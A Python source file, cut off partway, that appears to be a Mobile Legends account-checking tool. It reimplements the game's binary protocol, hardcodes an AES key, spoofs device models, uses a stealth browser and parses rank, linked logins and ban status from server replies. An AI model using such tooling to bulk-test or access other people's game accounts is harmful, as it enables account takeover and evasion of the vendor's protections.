import asyncio
import hashlib
import json
import math
import os
import sys
import time
import random
import socket
import struct
import zlib
import threading
import datetime
import concurrent.futures
from collections import deque, defaultdict
from datetime import datetime as dt
from enum import Enum
from typing import Any, Tuple, Optional, Dict

try:
    import zstandard as zstd
    from Crypto.Cipher import AES
except ImportError as e:
    print(f"[!] Missing dependency: {e}")
    print("    pip install zstandard pycryptodome")
    sys.exit(1)

try:
    from cloakbrowser import launch_async
except ImportError:
    print("[!] cloakbrowser not installed: pip install cloakbrowser")
    sys.exit(1)

try:
    from rich.console import Console
    from rich.layout import Layout
    from rich.live import Live
    from rich.panel import Panel
    from rich.table import Table
    from rich.text import Text
    from rich.align import Align
    from rich import box as _rbox
    _CONSOLE = Console(highlight=False)
except ImportError:
    print("[!] rich not installed: pip install rich")
    sys.exit(1)


# ═══════════════════════════════════════════════════════════════════
#  STYLE HELPERS  (mirrors MlChecker.py — no emoji, small caps)
# ═══════════════════════════════════════════════════════════════════

_SMALL_CAPS = str.maketrans(
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789",
    "ᴀʙᴄᴅᴇꜰɢʜɪᴊᴋʟᴍɴᴏᴘǫʀꜱᴛᴜᴠᴡxʏᴢᴀʙᴄᴅᴇꜰɢʜɪᴊᴋʟᴍɴᴏᴘǫʀꜱᴛᴜᴠᴡxʏᴢ₀₁₂₃₄₅₆₇₈₉",
)

ICONS = {
    "overview": "◈",
    "progress": "▸",
    "health":   "♡",
    "detects":  "◉",
    "titles":   "★",
    "valid":    "✦",
    "activity": "▤",
    "config":   "⚙",
    "retry":    "↻",
    "cooldown": "＝",
    "banned":   "⊘",
}

NEON = {
    "magenta": ("bright_magenta", "magenta"),
    "cyan":    ("bright_cyan", "cyan"),
    "green":   ("bright_green", "green"),
    "gold":    ("bright_yellow", "yellow"),
    "red":     ("bright_red", "red"),
}


def _sc(t: str) -> str:
    try:
        return t.translate(_SMALL_CAPS)
    except Exception:
        return t


def _panel_title(icon_key, label, palette="magenta", extra=""):
    icon = ICONS.get(icon_key, "✦")
    p1, p2 = NEON.get(palette, NEON["magenta"])
    extra_s = f" [bold white]{extra}[/]" if extra else ""
    return f"[bold {p1}]━━ .✦[/] [{p1}]{icon}[/] [bold {p2}]{_sc(label)}[/]{extra_s} [bold {p1}]━━[/]"


def _badge(text, color="bright_cyan"):
    return f"[bold black on {color}] {text} [/]"


def _badge_text(text, color="bright_cyan"):
    return Text.from_markup(_badge(text, color))


def _gradient_bar(value, max_value, width=10):
    if max_value <= 0:
        return "[grey30]" + "·" * width + "[/]"
    filled = max(0, min(width, int(round((value / max_value) * width))))
    if filled == 0:
        return "[grey30]" + "·" * width + "[/]"
    if filled == width:
        return f"[bright_green]{'█' * width}[/]"
    parts = []
    for i in range(filled):
        prog = i / max(1, filled - 1) if filled > 1 else 0
        if prog < 0.33:
            parts.append("[bright_cyan]█[/]")
        elif prog < 0.66:
            parts.append("[cyan]█[/]")
        else:
            parts.append("[bright_blue]█[/]")
    return "".join(parts) + "[grey30]" + "·" * (width - filled) + "[/]"


def _fmt_time(seconds):
    s = int(max(0, seconds))
    h, s = divmod(s, 3600)
    m, s = divmod(s, 60)
    return f"{h:02}:{m:02}:{s:02}"


def _short_rank(rank_str: str) -> str:
    s = (rank_str or "").strip()
    if not s:
        return "Unknown"
    if s.startswith("Mythical Immortal"): return "Immortal"
    if s.startswith("Mythical Glory"):    return "Glory"
    if s.startswith("Mythical Honor"):    return "Honor"
    if s.startswith("Mythic"):            return "Mythic"
    if s.startswith("Legend"):            return "Legend"
    if s.startswith("Epic"):              return "Epic"
    if s.startswith("Grandmaster"):       return "GM"
    if s.startswith("Master"):            return "Master"
    if s.startswith("Elite"):             return "Elite"
    if s.startswith("Warrior"):           return "Warrior"
    return "Unknown"


# ═══════════════════════════════════════════════════════════════════
#  SDP PROTOCOL
# ═══════════════════════════════════════════════════════════════════

class SdpDataType(Enum):
    INTEGER_POSITIVE = 0
    INTEGER_NEGATIVE = 1
    FLOAT = 2
    DOUBLE = 3
    STRING = 4
    LIST = 5
    DICT = 6
    STRUCT_BEGIN = 7
    STRUCT_END = 8


class SdpException(Exception):
    pass


class SdpStruct(dict):
    def __init__(self, data=None):
        super().__init__()
        self.data = b''
        self.offset = 0
        if isinstance(data, bytes):
            self.data = data
            self.offset = 0
            self._unpack_from_binary()
        elif data is not None:
            super().update(data)
            self._pack_to_binary()

    def _pack_to_binary(self):
        self.data = bytes([SdpDataType.STRUCT_BEGIN.value << 4])
        for tag, value in sorted(self.items()):
            self._pack(tag, value)
        self.data += bytes([SdpDataType.STRUCT_END.value << 4])

    def _unpack_from_binary(self):
        if not self.data:
            return
        if self.data[0] >> 4 == SdpDataType.STRUCT_BEGIN.value:
            self.offset = 1
        while self.offset < len(self.data):
            tag, value = self._unpack()
            if isinstance(value, SdpDataType) and value == SdpDataType.STRUCT_END:
                break
            self[tag] = value

    def _write_number(self, value: int) -> bytes:
        result = bytearray()
        while value >= 0x80:
            result.append((value & 0x7F) | 0x80)
            value >>= 7
        result.append(value & 0x7F)
        return bytes(result)

    def _read_number(self) -> int:
        n = 1
        val = self.data[self.offset] & 0x7F
        while (self.offset + n - 1) < len(self.data) and self.data[self.offset + n - 1] >= 0x80:
            if self.offset + n >= len(self.data):
                break
            val |= (self.data[self.offset + n] & 0x7F) << (7 * n)
            n += 1
        self.offset += n
        return val

    def _pack_header(self, tag: int, data_type: SdpDataType) -> None:
        if tag < 15:
            self.data += bytes([(data_type.value << 4) | tag])
        else:
            self.data += bytes([(data_type.value << 4) | 15])
            self.data += self._write_number(tag)

    def _pack(self, tag: int, value: Any) -> None:
        if isinstance(value, bool):
            self._pack_header(tag, SdpDataType.INTEGER_POSITIVE)
            self.data += self._write_number(1 if value else 0)
        elif isinstance(value, int):
            if value < 0:
                self._pack_header(tag, SdpDataType.INTEGER_NEGATIVE)
                self.data += self._write_number(-value)
            else:
                self._pack_header(tag, SdpDataType.INTEGER_POSITIVE)
                self.data += self._write_number(value)
        elif isinstance(value, float):
            self._pack_header(tag, SdpDataType.DOUBLE)
            packed = struct.pack("<d", value)
            self.data += self._write_number(len(packed)) + packed
        elif isinstance(value, (str, bytes)):
            self._pack_header(tag, SdpDataType.STRING)
            encoded = value.encode('utf-8') if isinstance(value, str) else value
            self.data += self._write_number(len(encoded)) + encoded
        elif isinstance(value, list):
            self._pack_header(tag, SdpDataType.LIST)
            self.data += self._write_number(len(value))
            for item in value:
                self._pack(0, item)
        elif isinstance(value, dict):
            if isinstance(value, SdpStruct):
                self._pack_header(tag, SdpDataType.STRUCT_BEGIN)
                for k, v in sorted(value.items()):
                    self._pack(k, v)
                self.data += bytes([SdpDataType.STRUCT_END.value << 4])
            else:
                self._pack_header(tag, SdpDataType.DICT)
                self.data += self._write_number(len(value))
                for k, v in sorted(value.items()):
                    self._pack(0, k)
                    self._pack(0, v)
        else:
            raise SdpException(f"Unsupported type: {type(value)}")

    def _unpack(self) -> Tuple[int, Any]:
        if self.offset >= len(self.data):
            return 0, None
        header = self.data[self.offset]
        tag = header & 0xF
        data_type = SdpDataType(header >> 4)
        self.offset += 1
        if tag == 15:
            tag = self._read_number()

        if data_type == SdpDataType.INTEGER_POSITIVE:
            return tag, self._read_number()
        elif data_type == SdpDataType.INTEGER_NEGATIVE:
            return tag, -self._read_number()
        elif data_type == SdpDataType.FLOAT:
            l = self._read_number()
            v = struct.unpack("<f", self.data[self.offset:self.offset + l])[0]
            self.offset += l
            return tag, v
        elif data_type == SdpDataType.DOUBLE:
            l = self._read_number()
            v = struct.unpack("<d", self.data[self.offset:self.offset + l])[0]
            self.offset += l
            return tag, v
        elif data_type == SdpDataType.STRING:
            l = self._read_number()
            raw = self.data[self.offset:self.offset + l]
            self.offset += l
            try:
                return tag, raw.decode('utf-8')
            except UnicodeDecodeError:
                return tag, raw
        elif data_type == SdpDataType.LIST:
            l = self._read_number()
            val = []
            for _ in range(l):
                _, item = self._unpack()
                val.append(item)
            return tag, val
        elif data_type == SdpDataType.DICT:
            l = self._read_number()
            val = {}
            for _ in range(l):
                _, k = self._unpack()
                _, v = self._unpack()
                val[k] = v
            return tag, val
        elif data_type == SdpDataType.STRUCT_BEGIN:
            sd = {}
            while True:
                st, sv = self._unpack()
                if isinstance(sv, SdpDataType) and sv == SdpDataType.STRUCT_END:
                    break
                sd[st] = sv
            return tag, SdpStruct(sd)
        elif data_type == SdpDataType.STRUCT_END:
            return tag, SdpDataType.STRUCT_END
        else:
            raise SdpException()

    def __repr__(self):
        return f"SdpStruct({dict(self)})"

    def copy(self):
        return SdpStruct(super().copy())

    def update(self, other):
        super().update(other)
        self._pack_to_binary()


# ═══════════════════════════════════════════════════════════════════
#  CONSTANTS
# ═══════════════════════════════════════════════════════════════════

_HERE = os.path.dirname(os.path.abspath(__file__))

HERO_ID_MAP = {
    1: "Miya", 2: "Balmond", 3: "Saber", 4: "Alice", 5: "Nana", 6: "Tigreal",
    7: "Alucard", 8: "Karina", 9: "Akai", 10: "Franco", 11: "Bane", 12: "Bruno",
    13: "Clint", 14: "Rafaela", 15: "Eudora", 16: "Zilong", 17: "Fanny", 18: "Layla",
    19: "Minotaur", 20: "Lolita", 21: "Hayabusa", 22: "Freya", 23: "Gord", 24: "Natalia",
    25: "Kagura", 26: "Chou", 27: "Sun", 28: "Alpha", 29: "Ruby", 30: "Yi Sun-shin",
    31: "Moskov", 32: "Johnson", 33: "Cyclops", 34: "Estes", 35: "Hilda", 36: "Aurora",
    37: "Lapu-Lapu", 38: "Vexana", 39: "Roger", 40: "Karrie", 41: "Gatotkaca", 42: "Harley",
    43: "Irithel", 44: "Grock", 45: "Argus", 46: "Odette", 47: "Lancelot", 48: "Diggie",
    49: "Hylos", 50: "Zhask", 51: "Helcurt", 52: "Pharsa", 53: "Lesley", 54: "Jawhead",
    55: "Angela", 56: "Gusion", 57: "Valir", 58: "Martis", 59: "Uranus", 60: "Hanabi",
    61: "Chang'e", 62: "Kaja", 63: "Selena", 64: "Aldous", 65: "Claude", 66: "Vale",
    67: "Leomord", 68: "Lunox", 69: "Hanzo", 70: "Belerick", 71: "Kimmy", 72: "Thamuz",
    73: "Harith", 74: "Minsitthar", 75: "Kadita", 76: "Faramis", 77: "Badang", 78: "Khufra",
    79: "Granger", 80: "Guinevere", 81: "Esmeralda", 82: "Terizla", 83: "X.Borg", 84: "Ling",
    85: "Dyrroth", 86: "Lylia", 87: "Baxia", 88: "Masha", 89: "Wanwan", 90: "Silvanna",
    91: "Cecilion", 92: "Carmilla", 93: "Atlas", 94: "Popol and Kupa", 95: "Yu Zhong",
    96: "Luo Yi", 97: "Benedetta", 98: "Khaleed", 99: "Barats", 100: "Brody", 101: "Yve",
    102: "Mathilda", 103: "Paquito", 104: "Gloo", 105: "Beatrix", 106: "Phoveus",
    107: "Natan", 108: "Aulus", 109: "Aamon", 110: "Valentina", 111: "Edith", 112: "Floryn",
    113: "Yin", 114: "Melissa", 115: "Xavier", 116: "Julian", 117: "Fredrinn", 118: "Joy",
    119: "Novaria", 120: "Arlott", 121: "Ixia", 122: "Nolan", 123: "Cici", 124: "Chip",
    125: "Zhuxin", 126: "Suyou", 127: "Lukas", 128: "Kalea", 129: "Zetian", 130: "Obsidia",
}

DEVICE_MODELS = [
    'Xiaomi:23049PCD8G', 'Xiaomi:2201123G', 'Xiaomi:22011211C', 'Xiaomi:2211133C',
    'Xiaomi:23078PND5G', 'Xiaomi:22101316G', 'Xiaomi:Redmi Note 12', 'Xiaomi:Redmi Note 12 Pro',
    'Xiaomi:Redmi Note 11', 'Xiaomi:Redmi 12C', 'Xiaomi:Redmi 10', 'Xiaomi:Mi 11',
    'Xiaomi:Mi 11 Ultra', 'Xiaomi:23013RK75G', 'Xiaomi:2304FPN6DG', 'Xiaomi:23054RA19I',
    'Xiaomi:Redmi Note 13', 'Xiaomi:POCO X6', 'Xiaomi:POCO M6', 'Xiaomi:Mi 14',
]

AES_KEY = bytes.fromhex('f5a193d50ade553e9835595f5cd75ddd')
AES_IV = b'\x00' * 16

BAN_REASON_MAP = {
    1: "Account Sharing / Selling", 2: "Boosting / Rank Manipulation",
    3: "Cheating / Hacking", 4: "Toxic Behavior", 5: "Payment Fraud / Refund Abuse",
    6: "Third-Party Software", 7: "Bug Exploitation", 8: "Impersonation",
    9: "Spam / Advertising", 10: "Inappropriate Name/Avatar", 11: "Match Fixing",
    12: "AFK / Griefing", 13: "Verbal Abuse", 14: "Hate Speech",
    15: "Threatening Violence", 16: "Sexual Harassment", 17: "Account Theft",
    18: "Illegal Trading", 19: "Mod / Plugin Use", 20: "Emulator Abuse",
    40: "Permanent Ban — Severe Violation", 41: "Permanent Ban — Repeat Offense",
    50: "Device Ban",
}

BAN_REASONS_EXTENDED = {
    1: "Verbal Abuse / Inappropriate Avatar or Name",
    2: "Toxic Behavior / In-Game Chat Violation",
    3: "Intentional Feeding / AFK / Griefing",
    7: "Illegal Diamond Top-up / Refund Fraud",
    21: "Using Plug-in Apps to Compromise Competitive Fairness",
    22: "Account Security Risk / Fraudulent Activity",
    23: "Unauthorized Account Access",
    88: "Device Hardware Ban (HWID)",
    99: "Permanent System Security Violation",
}
BAN_REASON_MAP.update(BAN_REASONS_EXTENDED)


def _resolve_ban_reason(code, fallback=""):
    if code is None:
        return fallback or "Unknown"
    try:
        ik = int(code)
        if ik in BAN_REASON_MAP:
            return BAN_REASON_MAP[ik]
    except (TypeError, ValueError):
        pass
    return fallback or f"Violation #{code}"


BIND_PREFIXES = [
    ("mt-and_", "moonton"), ("mt-ios_", "moonton"), ("mt_", "moonton"),
    ("fb-and_", "facebook"), ("fb-ios_", "facebook"), ("fb_", "facebook"),
    ("facebook_", "facebook"), ("gg_", "google"), ("google_", "google"),
    ("gp_", "google"), ("gpg_", "google"), ("tt_", "tiktok"), ("tiktok_", "tiktok"),
    ("vk_", "vk"), ("tg_", "telegram"), ("wa_", "whatsapp"),
    ("whatsapp_", "whatsapp"), ("apple_", "apple"), ("gc_", "apple"),
]

COUNTRY_CODE_NUM = {
    1: "US", 2: "GB", 3: "CA", 4: "AU", 5: "NZ", 6: "DE", 7: "FR",
    8: "ES", 9: "IT", 10: "NL", 11: "RU", 12: "TR", 13: "SA", 14: "AE",
    15: "EG", 16: "ZA", 17: "NG", 18: "KE", 19: "IN", 20: "PH",
    21: "ID", 22: "MY", 23: "SG", 24: "TH", 25: "VN", 26: "MM",
    27: "KH", 28: "LA", 29: "BN", 30: "TL", 31: "BD", 32: "PK",
    33: "LK", 34: "NP", 35: "JP", 36: "KR", 37: "CN", 38: "TW",
    39: "HK", 40: "MO", 41: "MN", 42: "BR", 43: "MX", 44: "AR",
    45: "CL", 46: "CO", 47: "PE", 48: "UA", 49: "KZ", 50: "PL",
    51: "PT", 52: "BR", 53: "MX", 54: "AR", 55: "CL",
}


# ═══════════════════════════════════════════════════════════════════
#  RANK / COLLECTOR / TIME / COUNTRY HELPERS
# ═══════════════════════════════════════════════════════════════════

_RANK_DEFINITIONS = [
    (0, 3, "Warrior III"), (4, 7, "Warrior II"), (8, 11, "Warrior I"),
    (12, 16, "Elite III"), (17, 21, "Elite II"), (22, 26, "Elite I"),
    (27, 31, "Master IV"), (32, 36, "Master III"), (37, 41, "Master II"), (42, 46, "Master I"),
    (47, 52, "Grandmaster V"), (53, 58, "Grandmaster IV"), (59, 64, "Grandmaster III"),
    (65, 70, "Grandmaster II"), (71, 76, "Grandmaster I"),
    (77, 82, "Epic V"), (83, 88, "Epic IV"), (89, 94, "Epic III"),
    (95, 100, "Epic II"), (101, 106, "Epic I"),
    (107, 112, "Legend V"), (113, 118, "Legend IV"), (119, 124, "Legend III"),
    (125, 130, "Legend II"), (131, 136, "Legend I"),
]


def map_rank(p: int) -> str:
    for lo, hi, name in _RANK_DEFINITIONS:
        if lo <= p <= hi:
            return name
    if 137 <= p <= 161:
        return f"Mythic {p - 136}"
    if 162 <= p <= 186:
        return f"Mythical Honor {p - 136}"
    if 187 <= p <= 236:
        return f"Mythical Glory {p - 136}"
    if 237 <= p <= 9999:
        return f"Mythical Immortal {p - 136}"
    return "Unknown"


def map_collector_point(point: int) -> str:
    if point < 1000:
        return "No Tier"
    tiers = [
        (1000, 4000, "Amateur Collector"), (4000, 10000, "Junior Collector"),
        (10000, 22000, "Seasoned Collector"), (22000, 44000, "Expert Collector"),
        (44000, 84000, "Renowned Collector"), (84000, 160000, "Exalted Collector"),
        (160000, 280000, "Mega Collector"), (280000, float('inf'), "World Collector"),
    ]
    for min_p, max_p, name in tiers:
        if min_p <= point < max_p:
            if name == "World Collector":
                return "World Collector"
            per_level = (max_p - min_p) / 5
            level = int((point - min_p) // per_level)
            roman = ["V", "IV", "III", "II", "I"][min(level, 4)]
            return f"{name} {roman}"
    return "Unknown"


def parse_skin_counts(tag_118) -> dict:
    if not tag_118 or not isinstance(tag_118, dict):
        return {}
    skin_data = None
    for k in (4, '4'):
        v = tag_118.get(k)
        if isinstance(v, dict) and v:
            skin_data = v
            break
    if skin_data is None:
        skin_data = tag_118
    if not isinstance(skin_data, dict):
        return {}
    skin_types = {
        6: "Supreme Skins",
        5: "Grand Skins",
        4: "Exquisite Skins",
        3: "Deluxe Skins",
        2: "Exceptional Skins",
        1: "Common Skins",
    }
    skin_counts = {}
    total = 0
    for sid, cnt in skin_data.items():
        try:
            sid_int = int(sid)
        except (ValueError, TypeError):
            continue
        if sid_int in skin_types:
            skin_counts[skin_types[sid_int]] = cnt
            total += cnt
    if total > 0:
        skin_counts["Total Skins"] = total
    return skin_counts


def format_timestamp(ts: int) -> str:
    try:
        if not ts or ts == 0:
            return "Never"
        utc_dt = dt.utcfromtimestamp(int(ts))
        pht = utc_dt + datetime.timedelta(hours=8)
        return pht.strftime("%Y-%m-%d %H:%M:%S")
    except Exception:
        return "Unknown"


def format_timestamp_full(ts: int) -> str:
    try:
        if not ts or ts == 0:
            return "N/A"
        utc_dt = dt.utcfromtimestamp(int(ts))
        pht = utc_dt + datetime.timedelta(hours=8)
        return pht.strftime("%Y-%m-%d %H:%M:%S")
    except Exception:
        return "Invalid timestamp"


def get_hero_history(tag_91):
    return [HERO_ID_MAP.get(hid, f"Unknown({hid})") for hid in reversed(tag_91)][:5]


_COUNTRY_NAMES = {
    "ph": "Philippines", "id": "Indonesia", "my": "Malaysia",
    "sg": "Singapore", "th": "Thailand", "vn": "Vietnam",
    "mm": "Myanmar", "kh": "Cambodia", "la": "Laos", "bn": "Brunei",
    "tl": "Timor-Leste", "in": "India", "pk": "Pakistan",
    "bd": "Bangladesh", "lk": "Sri Lanka", "np": "Nepal",
    "us": "United States", "gb": "United Kingdom", "ca": "Canada",
    "au": "Australia", "nz": "New Zealand", "br": "Brazil",
    "mx": "Mexico", "ar": "Argentina", "cl": "Chile", "co": "Colombia",
    "pe": "Peru", "ru": "Russia", "ua": "Ukraine", "kz": "Kazakhstan",
    "tr": "Turkey", "sa": "Saudi Arabia", "ae": "UAE", "eg": "Egypt",
    "ma": "Morocco", "ng": "Nigeria", "za": "South Africa", "ke": "Kenya",
    "jp": "Japan", "kr": "South Korea", "cn": "China", "tw": "Taiwan",
    "hk": "Hong Kong", "mo": "Macau", "mn": "Mongolia",
    "de": "Germany", "fr": "France", "es": "Spain", "it": "Italy",
    "nl": "Netherlands", "pl": "Poland", "pt": "Portugal",
}


def country_name(code: str) -> str:
    if not code or not isinstance(code, str):
        return "Unknown"
    c = code.strip().lower()
    if len(c) != 2:
        return code
    return _COUNTRY_NAMES.get(c, c.upper())


def country_name_from_num(num) -> str:
    try:
        n = int(num)
    except (TypeError, ValueError):
        return "Unknown"
    return COUNTRY_CODE_NUM.get(n, f"Code {n}")


def extract_created_location(role_info, player=None):
    code = ""
    region = ""
    city = ""

    if isinstance(role_info, dict):
        loc144 = role_info.get(144)
        if isinstance(loc144, dict):
            for v in loc144.values():
                if isinstance(v, dict):
                    parts = v.get(3)
                    if isinstance(parts, list) and parts:
                        raw = parts[0]
                        if isinstance(raw, str) and "|" in raw:
                            split = raw.split("|")
                            code = split[0].strip()
                            region = split[1].strip() if len(split) > 1 else ""
                            city = split[2].strip() if len(split) > 2 else ""
                            break

        if not code:
            c136 = role_info.get(136)
            if isinstance(c136, str) and 1 < len(c136) <= 3:
                code = c136.strip()

    if not code and isinstance(player, dict):
        c97 = player.get(97)
        if isinstance(c97, str) and 1 < len(c97) <= 3:
            code = c97.strip()

    return {
        "code": code.lower() if code else "",
        "country": country_name(code) if code else "Unknown",
        "region": region or "",
        "city": city or "",
    }


# ═══════════════════════════════════════════════════════════════════
#  ADVANCED PARSERS
# ═══════════════════════════════════════════════════════════════════

def _parse_top_heroes(hero_list):
    out = []
    if not isinstance(hero_list, list):
        return out
    for h in hero_list[:3]:
        if isinstance(h, dict):
            hid = h.get(0)
            out.append({
                'hero_id':   hid,
                'hero_name': HERO_ID_MAP.get(hid, f"Unknown({hid})"),
                'zone_id':   h.get(1),
                'nickname':  h.get(2, '') or '',
                'level':     h.get(3),
                'avatar':    h.get(4, '') or '',
                'win_count': h.get(6, 0),
                'flag':      h.get(7, 0),
            })
    return out


def _parse_season_history(season_list):
    out = []
    if not isinstance(season_list, list):
        return out
    for s in season_list:
        if isinstance(s, dict):
            pts = s.get(1, 0) or 0
            out.append({
                'season_id':   s.get(0),
                'rank_points': pts,
                'rank_name':   map_rank(pts) if pts else "Unknown",
                'tier':        s.get(2),
                'ended_at':    format_timestamp_full(s.get(3, 0)),
            })
    return out


def _parse_all_roles(result):
    out = []
    if not result or not isinstance(result.get(2), list):
        return out
    for r in result.get(2):
        if isinstance(r, dict):
            out.append({
                'role_id':        r.get(1),
                'zone_id':        r.get(0),
                'nickname':       r.get(2, '') or '',
                'level':          r.get(3),
                'last_active_ts': format_timestamp_full(r.get(4, 0)),
                'server_name':    f"s{r.get(0)}",
            })
    return out


def _parse_server_name(result):
    if not result or not isinstance(result.get(3), list):
        return 'Unknown'
    for s in result.get(3):
        if isinstance(s, dict):
            return s.get(1, 'Unknown')
    return 'Unknown'


def _parse_hero_usage(tag_143):
    if not isinstance(tag_143, list) or not tag_143:
        return []
    ranked = []
    for idx, games in enumerate(tag_143):
        try:
            g = int(games)
        except (TypeError, ValueError):
            continue
        if g > 10:
            hid = idx
            ranked.append({
                'hero_id':   hid,
                'hero_name': HERO_ID_MAP.get(hid, f"Unknown({hid})"),
                'games':     g,
            })
    ranked.sort(key=lambda x: x['games'], reverse=True)
    return ranked[:5]


def _parse_achievements(tag_92):
    out = []
    if not isinstance(tag_92, list):
        return out
    for a in tag_92:
        if isinstance(a, dict):
            out.append({
                'id':       a.get(0),
                'progress': a.get(2, 0),
                'unlocked': format_timestamp_full(a.get(4, 0)) if a.get(4) else None,
            })
    return out


# ═══════════════════════════════════════════════════════════════════
#  BAN / BIND PARSING  (accurate)
# ═══════════════════════════════════════════════════════════════════

# Known SDP tags where Moonton stores ban data (in 10208, 20001, role detail)
#   tag 6  -> ban_reason_id (int)        tag 7  -> ban_expire_ts (int)
#   tag 24 -> ban_status   (0=clean,1)   tag 25 -> ban_reason (str)
#   tag 41 -> ban_type (int)             tag 43 -> ban_appeal_url (str)
#   tag 44 -> ban_issued_ts (int)
_BAN_REASON_TAGS = (6, 25)
_BAN_STATUS_TAGS = (24,)
_BAN_FLAG_TAGS   = (7, 41, 43, 44)
_BAN_REASON_KEYS = {
    "ban_reason", "banreason", "ban_reason_text", "banned_reason",
    "ban_message", "banreasonstr", "banreasonstring",
}
_BAN_STATUS_KEYS = {"ban_status", "banstatus", "banned", "is_banned", "isbanned"}
_BAN_CODE_KEYS   = {"ban_reason_id", "banreasonid", "ban_type", "bantype",
                    "ban_id", "banid", "reason_id", "reasonid"}
_BAN_EXPIRE_KEYS = {"ban_expire", "banexpire", "ban_expire_ts", "banexpirets",
                    "ban_end", "banend", "ban_until", "banuntil"}
_BAN_ISSUE_KEYS  = {"ban_issue", "banissue", "ban_issued_ts", "banissuedts"}

# Valid Moonton ban codes. Anything outside this set is *not* treated as a ban.
_VALID_BAN_CODES = set(range(1, 26)) | {40, 41, 50, 88, 99}

_TS_MIN = 1_451_577_600            # 2016-01-01
_TS_MAX = int(time.time()) + 86400  # now + 1 day


def _valid_ts(t) -> bool:
    try:
        t = int(t)
    except (TypeError, ValueError):
        return False
    return _TS_MIN <= t <= _TS_MAX


def _norm_bool(v) -> Optional[bool]:
    """Return True/False if v unambiguously encodes a boolean, else None."""
    if isinstance(v, bool):
        return v
    if isinstance(v, int):
        if v == 1:
            return True
        if v == 0:
            return False
    if isinstance(v, str):
        s = v.strip().lower()
        if s in ("1", "true", "yes", "y", "banned", "ban"):
            return True
        if s in ("0", "false", "no", "n", "clean", "none", ""):
            return False
    return None


def _valid_ban_code(code) -> Optional[int]:
    try:
        ic = int(code)
    except (TypeError, ValueError):
        return None
    return ic if ic in _VALID_BAN_CODES else None


def _walk_dicts(obj, depth=0, max_depth=10):
    """Yield every dict in the tree (including obj itself)."""
    if depth > max_depth:
        return
    if isinstance(obj, dict):
        yield obj
        for v in obj.values():
            if isinstance(v, (dict, list)):
                yield from _walk_dicts(v, depth + 1, max_depth)
    elif isinstance(obj, list):
        for item in obj:
            if isinstance(item, (dict, list)):
                yield from _walk_dicts(item, depth + 1, max_depth)


def _scan_for_ban(packet: dict, deep: bool = False) -> dict:
    """
    Scan a response packet for ban fields.

    deep=False (default) inspects only the packet's own top level. Nested SDP
    structs reuse the same numeric tags for unrelated data, so walking the whole
    tree produced a "banned" verdict for nearly every account.

    deep=True is reserved for kick / ban notification packets (20001), which are
    ban-specific by definition.
    """
    out = {
        "ban_code": None,
        "ban_reason": "",
        "ban_status": None,
        "ban_expire": None,
        "ban_issued": None,
        "appeal": "",
        "evidence": "",
    }
    if not isinstance(packet, dict):
        return out

    scopes = list(_walk_dicts(packet)) if deep else [packet]

    for d in scopes:
        if 24 in d:
            b = _norm_bool(d[24])
            if b is False and out["ban_status"] is None:
                out["ban_status"] = False
                out["evidence"] = out["evidence"] or "tag24=0"
            elif b is True and out["ban_status"] is None:
                out["ban_status"] = True
                out["evidence"] = out["evidence"] or "tag24=1"
        if 6 in d and out["ban_code"] is None:
            code = _valid_ban_code(d[6])
            if code is not None:
                out["ban_code"] = code
                out["evidence"] = out["evidence"] or "tag6"
        if 25 in d and not out["ban_reason"] and isinstance(d[25], str) and d[25].strip():
            out["ban_reason"] = d[25].strip()
            out["evidence"] = out["evidence"] or "tag25"
        if 7 in d and out["ban_expire"] is None and _valid_ts(d[7]):
            out["ban_expire"] = int(d[7])
            out["evidence"] = out["evidence"] or "tag7"
        if 44 in d and out["ban_issued"] is None and _valid_ts(d[44]):
            out["ban_issued"] = int(d[44])
            out["evidence"] = out["evidence"] or "tag44"
        if 41 in d and out["ban_code"] is None:
            code = _valid_ban_code(d[41])
            if code is not None:
                out["ban_code"] = code
                out["evidence"] = out["evidence"] or "tag41"
        if 43 in d and not out["appeal"] and isinstance(d[43], str) and d[43].strip():
            out["appeal"] = d[43].strip()

    for d in scopes:
        for k, v in d.items():
            if not isinstance(k, str):
                continue
            kl = k.strip().lower()
            if kl in _BAN_STATUS_KEYS and out["ban_status"] is None:
                b = _norm_bool(v)
                if b is not None:
                    out["ban_status"] = b
                    out["evidence"] = out["evidence"] or kl
            elif kl in _BAN_CODE_KEYS and out["ban_code"] is None:
                code = _valid_ban_code(v)
                if code is not None:
                    out["ban_code"] = code
                    out["evidence"] = out["evidence"] or kl
            elif kl in _BAN_REASON_KEYS and not out["ban_reason"]:
                if isinstance(v, str) and v.strip():
                    out["ban_reason"] = v.strip()
                    out["evidence"] = out["evidence"] or kl
            elif kl in _BAN_EXPIRE_KEYS and out["ban_expire"] is None and _valid_ts(v):
                out["ban_expire"] = int(v)
            elif kl in _BAN_ISSUE_KEYS and out["ban_issued"] is None and _valid_ts(v):
                out["ban_issued"] = int(v)
    return out


def _ban_signals(scan: dict) -> int:
    n = 0
    if scan.get("ban_status") is True:
        n += 1
    if scan.get("ban_code") is not None:
        n += 1
    if scan.get("ban_reason"):
        n += 1
    if scan.get("ban_expire") or scan.get("ban_issued"):
        n += 1
    if scan.get("appeal"):
        n += 1
    return n


def inspect_ban(obj, deep=True):
    """Ban scan for kick / notification packets (20001)."""
    scan = _scan_for_ban(obj if isinstance(obj, dict) else {}, deep=deep)
    if _ban_signals(scan) < 1:
        return {}
    if scan["ban_status"] is False and scan["ban_code"] is None:
        return {}
    result = {}
    if scan["ban_code"] is not None:
        result["ban_code"] = scan["ban_code"]
        result["ban_reason"] = _resolve_ban_reason(scan["ban_code"], scan["ban_reason"])
    elif scan["ban_reason"]:
        result["ban_reason"] = scan["ban_reason"]
    if scan["ban_status"] is True:
        result["ban_flag"] = True
    if scan["ban_expire"]:
        result["ban_expire"] = scan["ban_expire"]
    if scan["ban_issued"]:
        result["ban_issued"] = scan["ban_issued"]
    if scan["evidence"]:
        result["evidence"] = scan["evidence"]
    return result


def is_banned_from_packet(packet: dict, min_signals: int = 2) -> Tuple[bool, str, Optional[int]]:
    """
    Ban decision for account / role packets.

    Needs more than one independent signal: numeric SDP tags such as
    6 / 7 / 24 / 25 / 41 / 44 also show up in ordinary profile packets, so a
    single unrelated tag is not a ban.
    """
    scan = _scan_for_ban(packet or {}, deep=False)
    if scan["ban_status"] is False and scan["ban_code"] is None:
        return False, "", None
    if _ban_signals(scan) < max(1, int(min_signals)):
        return False, "", None
    reason = _resolve_ban_reason(scan["ban_code"], scan["ban_reason"])
    return True, reason, scan["ban_code"]


def _extract_bind_value(plat, bind_id, info):
    if not isinstance(info, dict) or not info:
        return "Linked"

    strings = []

    def walk(obj, depth=0):
        if depth > 4:
            return
        if isinstance(obj, dict):
